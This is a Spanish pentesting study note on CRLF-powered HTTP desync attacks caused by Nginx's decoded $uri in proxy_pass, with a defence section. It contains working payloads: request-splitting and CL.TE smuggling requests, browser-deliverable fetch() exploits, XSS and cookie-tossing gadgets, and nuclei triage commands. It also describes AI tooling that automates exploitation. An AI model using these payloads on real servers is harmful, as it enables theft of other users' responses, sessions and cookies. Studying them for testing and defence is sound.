---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - HTTP/CRLF
  - HTTP/Request-Smuggling
Descripción: "La investigación de 2026 que reclasificó la inyección de cabeceras de 'low' a crítica: un %0d%0a en el path de un Nginx mal configurado es un desync completo"
Fecha de actualización: 2026-12-18
Nota previa: "[[19 - Response queue poisoning y pause-based desync]]"
Nota siguiente: "[[21 - Shared-Parser Confusion y los vectores de HTTP Terminator]]"
Area: "[[HTTP Attacks.base|HTTP Attacks]]"
---

Esta nota corrige una creencia que las notas del bloque CRLF ([[01 - Introducción a CRLF Injection|01]]–[[05 - Prevención y herramientas de CRLF|05]]) recogían como consenso: que el CRLF "clásico" está mitigado y que en bug bounty <mark style="background: #FFB8EBA6;">"suele encadenarse más que explotarse solo"</mark>. En agosto de 2026 eso dejó de ser cierto. <mark style="background: #FFB86CA6;">Una inyección de CRLF en la petición que el proxy envía **upstream** no es un bug de severidad baja: es un desync completo</mark>, con robo de peticiones ajenas, envenenamiento de caché y bypass de controles de acceso.

La diferencia respecto a todo lo visto hasta aquí es **dónde** se inyecta. El [[03 - HTTP Response Splitting|response splitting]] inyecta en la **respuesta** que el servidor te devuelve a ti. Esto inyecta en la **petición** que el front-end reenvía al back-end, y ahí el `\r\n` no parte una respuesta: <mark style="background: #8000E1A6;">parte la **frontera de petición** en el stream compartido</mark>.

> [!info]+ Procedencia
> *CRLF-Powered Desync Attacks: Beheading HTTP Streams* — **Tom Stacey** (PortSwigger) y **Tobia Righi** (TurtleSec), publicado el **5-ago-2026**, presentado en Black Hat USA y DEF CON. Continuación: *Making HTTP header injection critical with one prompt* (Tom Stacey, 4-nov-2026). Ninguno de los dos asigna CVEs: no es un bug de producto, es un **patrón de configuración**.

# La causa raíz: `$uri` en Nginx

El caso canónico es una línea de configuración que parece inocente y está en miles de despliegues:

```nginx
location / {
    proxy_pass http://backend$uri;   # ← aquí vive el bug
}
```

El mecanismo exacto, que es lo que hay que entender: <mark style="background: #ADCCFFA6;">Nginx **decodifica el porcentaje** de `$uri`</mark>. Cuando interpola esa variable para construir la petición upstream, un `%0d%0a` de tu URL se convierte en un **CRLF real** dentro de la petición que Nginx escribe hacia el back-end.

```text
Tú envías:        GET /%0d%0aX-Probe:%201 HTTP/1.1
Nginx construye:  GET / HTTP/1.1
                  X-Probe: 1          ← línea nueva, creada por tu %0d%0a
                  Host: backend
```

El front-end ve **una** petición cuyo path está percent-encoded y le parece normal. El back-end ve **líneas nuevas**, y por tanto cabeceras nuevas o peticiones nuevas. Esa asimetría es, exactamente, la definición de desync.

Afecta igual a `$document_uri`, a la directiva `return` (`return 302 https://example.com$uri;`) y a cualquier **variable de regex** cuyo patrón no excluya el espacio en blanco. Y como **OpenResty** y **Tengine** están construidos sobre Nginx, heredan el problema.

# Detección: las sondas de código de estado predecible

Lo elegante de esta investigación es su método de detección. En vez de buscar reflejos, se inyecta algo cuyo **efecto en el parser upstream es un código de estado conocido**. Si lo recibes, el CRLF llegó.

| Sonda | Qué se inyecta | Respuesta esperada |
| - | - | - |
| **Versión falsa** | una request line con `HTTP/13.37` | `505 Version Not Supported` |
| **TE inválido** | `Transfer-Encoding: x` | `501 Not Implemented` |
| **Estructura rota** | un `HTTP/1.1` en medio de las cabeceras | `400 Bad Request` |

La sonda de estructura, byte a byte, ilustra el principio mejor que ninguna explicación:

```http
GET /%20HTTP/1.1%0d%0aContent-Length:%20X%0d%0aX:%20x HTTP/1.1
Host: example.com
```

Lo que llega upstream:

```http
GET / HTTP/1.1
Content-Length: X
X: x HTTP/1.1          ← el "HTTP/1.1" original cae como valor de cabecera
Host: example.com
```

El `Content-Length: X` (una `X`, no un número) es inválido → `400 Bad Request`. <mark style="background: #FF5582A6;">Ese 400 es la prueba</mark>: significa que el back-end **parseó** tu inyección como cabecera. Un 400 "normal" no aparecería, porque tu petición original estaba perfectamente formada.

> [!important]+ Por qué un código de estado es mejor sonda que un reflejo
> Buscar reflejos exige que la app te devuelva algo. Las sondas de estado funcionan **a ciegas**: no necesitas que nada se refleje, solo que el parser upstream reaccione. Eso las hace aplicables a endpoints opacos, APIs sin salida y rutas sin cuerpo. Es la misma filosofía que la detección por timing de [[07 - CL.TE|CL.TE]]: <mark style="background: #FFB8EBA6;">medir la reacción del parser, no el contenido de la respuesta</mark>.

En los ejemplos originales la región inyectada se marca con etiquetas de **Hackvertor** (`<@urlencode_all>…</@urlencode_all>`), que codifica por ti todo lo que va dentro — imprescindible, porque escribir estos payloads a mano es donde se cometen los errores.

# Explotación 1 · Request splitting → response queue poisoning

Con un **doble** CRLF se cierra el bloque de cabeceras y empieza una petición nueva. Upstream llegan **dos** peticiones donde el front-end contó una:

```http
GET /%20HTTP/1.1%0d%0aHost:%20example.com%0d%0aConnection:%20keep-alive%0d%0a%0d%0aTRACE%20/%20HTTP/1.1%0d%0aX:%20x HTTP/1.1
Host: example.com
```

Decodificado, el back-end lee:

```http
GET / HTTP/1.1
Host: example.com
Connection: keep-alive

TRACE / HTTP/1.1
X: x HTTP/1.1
```

Dos peticiones, dos respuestas, **un solo hueco en la cola del front-end**. La confirmación es visual: varios `200 OK` y luego un <mark style="background: #FF5582A6;">`405 Method Not Allowed`</mark> — la respuesta al `TRACE` que colaste, servida a quien pidió otra cosa. Eso es [[19 - Response queue poisoning y pause-based desync|response queue poisoning]], y su impacto es doble: cosechas respuestas ajenas **y** causas denegación de servicio al resto.

El `Connection: keep-alive` inyectado es *"sometimes required, but not always"* según los autores; merece probarse con y sin él.

# Explotación 2 · CL.TE con una sola cabecera

No hace falta el doble CRLF. Basta inyectar **una** cabecera —un `Transfer-Encoding: chunked`— junto a un `Content-Length` legítimo para reproducir un [[07 - CL.TE|CL.TE]] de libro:

```http
POST /%20HTTP/1.1%0d%0aTransfer-Encoding:%20chunked%0d%0aFoo:%20bar HTTP/1.1
Host: example.com
Content-Length: 13

d
x=y
0

```

El front-end usa su `Content-Length: 13`; el back-end recibe el `Transfer-Encoding: chunked` inyectado y le da precedencia. La detección es por **timing**, igual que en el CL.TE clásico: el back-end se queda esperando un chunk que no llega y la petición hace `-TIMEOUT-`.

Con ese primitivo, la explotación es la de siempre — smugglear un `POST /user/update?name=...` que se ejecute con la cookie de la víctima, o capturar su petición entera.

# Explotación 3 · Entrega desde el navegador

<mark style="background: #FFB86CA6;">Lo que convierte esto en crítico: la mayoría de estos desyncs son entregables desde un navegador</mark>, porque el payload vive en la **URL**. No necesitas acceso al socket ni acertar una ventana de tiempo en el servidor: basta con que la víctima cargue tu página.

```javascript
// Request splitting: el payload va en la propia URL
fetch('https://example.com/%20HTTP/1.1%0d%0aHost:%20example.com%0d%0a' +
      'Connection:%20keep-alive%0d%0a%0d%0aGET%20/...', {
  mode: 'no-cors', credentials: 'include'
});

// CL.TE: el TE va en la URL, el cuerpo chunked en el body del fetch
fetch('https://example.com/%20HTTP/1.1%0d%0aTransfer-Encoding:%20chunked%0d%0aFoo:%20bar', {
  method: 'POST',
  body: '0\r\n\r\nTRACE / HTTP/1.1\r\nX: x',
  mode: 'no-cors', credentials: 'include'
});
```

Es la misma mecánica del [[17 - Client-side desync y browser-powered desync|client-side desync]], y los autores llegan a describir un **desync worm**: cada víctima infectada entrega el payload a la siguiente.

# Los gadgets: de desync a impacto

Un desync sin gadget es ruido. Los que documenta la investigación:

| Gadget | Mecánica | Impacto |
| - | - | - |
| **HEAD technique** | Apilar un `HEAD /50x.html` y un `GET /status<svg/onload=...>` tras un `Content-Length: 23`. El `HEAD` no trae cuerpo, así que el front-end **sobre-lee** la respuesta siguiente | `307` cuyo `Location` refleja el payload → <mark style="background: #FFB86CA6;">XSS y robo de cookies `HttpOnly`</mark> |
| **`Expect: 100-continue`** | Inyectarlo devuelve un `HTTP/1.1 100 Continue`. Además puede hacer que el front-end **se salte el stripping** de cabeceras sensibles del origen | Fuga de cabeceras internas |
| **Tunnelling** | Cuando el desync completo falla, el canal sigue sirviendo para alcanzar rutas que el front-end bloquea | Bypass de control de acceso (caso real: leer `/config`) |
| **Over-read por `Range`** | Pedir rangos para que el front-end lea de más en el stream | Fuga de respuesta ajena |
| **Inyección en la respuesta** | `return 302 https://example.com$uri;` + `GET /%0d%0aSet-Cookie:%20Sess=abc%0d%0a%0d%0a` | **Cookie tossing** ([[10 - Ataques a tokens de sesión\|fijación de sesión]]) |

> [!warning]+ El Cloudflare `CDN-Cache-Control`
> Un detalle operativo de la investigación que vale su peso: la cabecera `CDN-Cache-Control` <mark style="background: #FF5582A6;">**instruye a Cloudflare a eliminar** la cabecera de respuesta que le indiques</mark>. Es un primitivo de supresión: inyectándola puedes hacer que el CDN borre cabeceras de seguridad de la respuesta antes de servirla.

# Lo que pagó (y por qué importa)

Los autores publican las recompensas, y son el argumento más contundente contra el "header injection = low":

| Caso | Recompensa |
| - | - |
| Robo de token en una telco | **$20.000** |
| XSS en una plataforma de streaming | $5.000 |
| Cookie tossing en TikTok | $4.500 |
| Desync con restricción por IP | $3.255 |
| Carrito y cambio de email en un shop | $2.200 |

Y el caso de mayor alcance, sin cifra pública: un CDN donde el desync permitió <mark style="background: #FFB86CA6;">capturar cookies de sesión y tokens de autenticación de **miles de aplicaciones**</mark>.

> [!danger]+ "Desync Disaster": el riesgo de hacer esto en producción
> La propia publicación dedica una sección a un incidente propio: un desync mal calibrado tiene impacto **cruzado y no intencionado** sobre usuarios reales. Recordatorio serio para bug bounty: un RQP activo <mark style="background: #FF5582A6;">roba respuestas de personas reales y causa DoS a las demás</mark>. En cuanto veas datos ajenos, **para y reporta**. Seguir recolectando es acceso no autorizado, sin matices.

# Arsenal

| Herramienta | Qué hace |
| - | - |
| [`crlf-powered-desync-scanner`](https://github.com/t0xodile/crlf-powered-desync-scanner) | Extensión de Burp de los propios autores, con las sondas de estado |
| [`crlf-desyncs`](https://github.com/turtlesec-software/crlf-desyncs) | Plantillas `nuclei` de Tobia Righi, para triage masivo |
| **Hackvertor** | Codifica la región inyectada (`<@urlencode_all>`) sin errores manuales |
| **Burp Scanner** | Nueva comprobación **"HTTP Request Header Injection"** |
| **Burp AT** | Skills *CRLF-Powered Desync* y *CRLF-Powered Tunnelling*, **activas por defecto**. Recorren las fases: localizar la inyección upstream → validar el desync → buscar gadget → explotar; y caen a tunnelling si el desync completo falla |

```shell-session
# Triage masivo con las plantillas de la investigación
$ nuclei -t crlf-desyncs/ -l urls.txt
```

# Nota histórica: el reverse desync de Amit Klein

La idea no es nueva del todo. **Amit Klein** describió en **2004** el *reverse desync*: inyectar `Content-Length: 0` por el mismo mecanismo.

```http
GET /%0d%0aContent-Length:%200%0d%0a%0d%0a HTTP/1.1
```

Los autores reportan que hoy esto queda **bloqueado** por el *stacked-response problem* —el front-end sobre-lee la segunda respuesta y resetea la conexión— y que <mark style="background: #FFB8EBA6;">no han conseguido saltárselo</mark>. Vale la pena saberlo para no perder tiempo con él… y para reconocer que el mismo obstáculo es el que resuelve la [[21 - Shared-Parser Confusion y los vectores de HTTP Terminator|técnica del dangling byte]].

# Defensa

La corrección es de **configuración**, no de código de aplicación:

- <mark style="background: #FF5582A6;">**No usar `$uri` ni `$document_uri` dentro de `proxy_pass` ni de `return`**</mark>. Según los autores, esto lo arregla "en la mayoría de los casos". La alternativa es `$request_uri` (que **no** se decodifica) o construir la ruta upstream explícitamente.
- No crear variables de regex cuyo patrón **no excluya el espacio en blanco**.
- Revisar **OpenResty** y **Tengine** con el mismo criterio.
- Y la de fondo, otra vez: <mark style="background: #FF5582A6;">**HTTP/2 upstream**</mark>. Con framing explícito por frame, un `\r\n` en un valor no puede partir una frontera de petición. La tesis de [[18 - Desync a nivel de conexión - 0.CL, CL.0 y el doble desync|*HTTP/1.1 Must Die*]] aplica íntegra aquí.

La frase con la que cierran los autores resume la nota entera: las inyecciones de cabecera **no son bugs de bajo impacto**, y estos desyncs *"aren't going anywhere, while Nginx exists"*.

## Fuentes

- [CRLF-Powered Desync Attacks: Beheading HTTP Streams](https://portswigger.net/research/crlf-powered-desync-attacks) — Tom Stacey (PortSwigger) y Tobia Righi (TurtleSec), 5-ago-2026
- [Making HTTP header injection critical with one prompt](https://portswigger.net/research/making-http-header-injection-critical-with-one-prompt) — Tom Stacey, 4-nov-2026 — las skills de Burp AT y la comprobación del Scanner
- [crlf-powered-desync-scanner](https://github.com/t0xodile/crlf-powered-desync-scanner) · [crlf-desyncs (plantillas nuclei)](https://github.com/turtlesec-software/crlf-desyncs)
- [James Kettle — HTTP/1.1 Must Die](https://portswigger.net/research/http1-must-die) (2025) — la mitigación de fondo
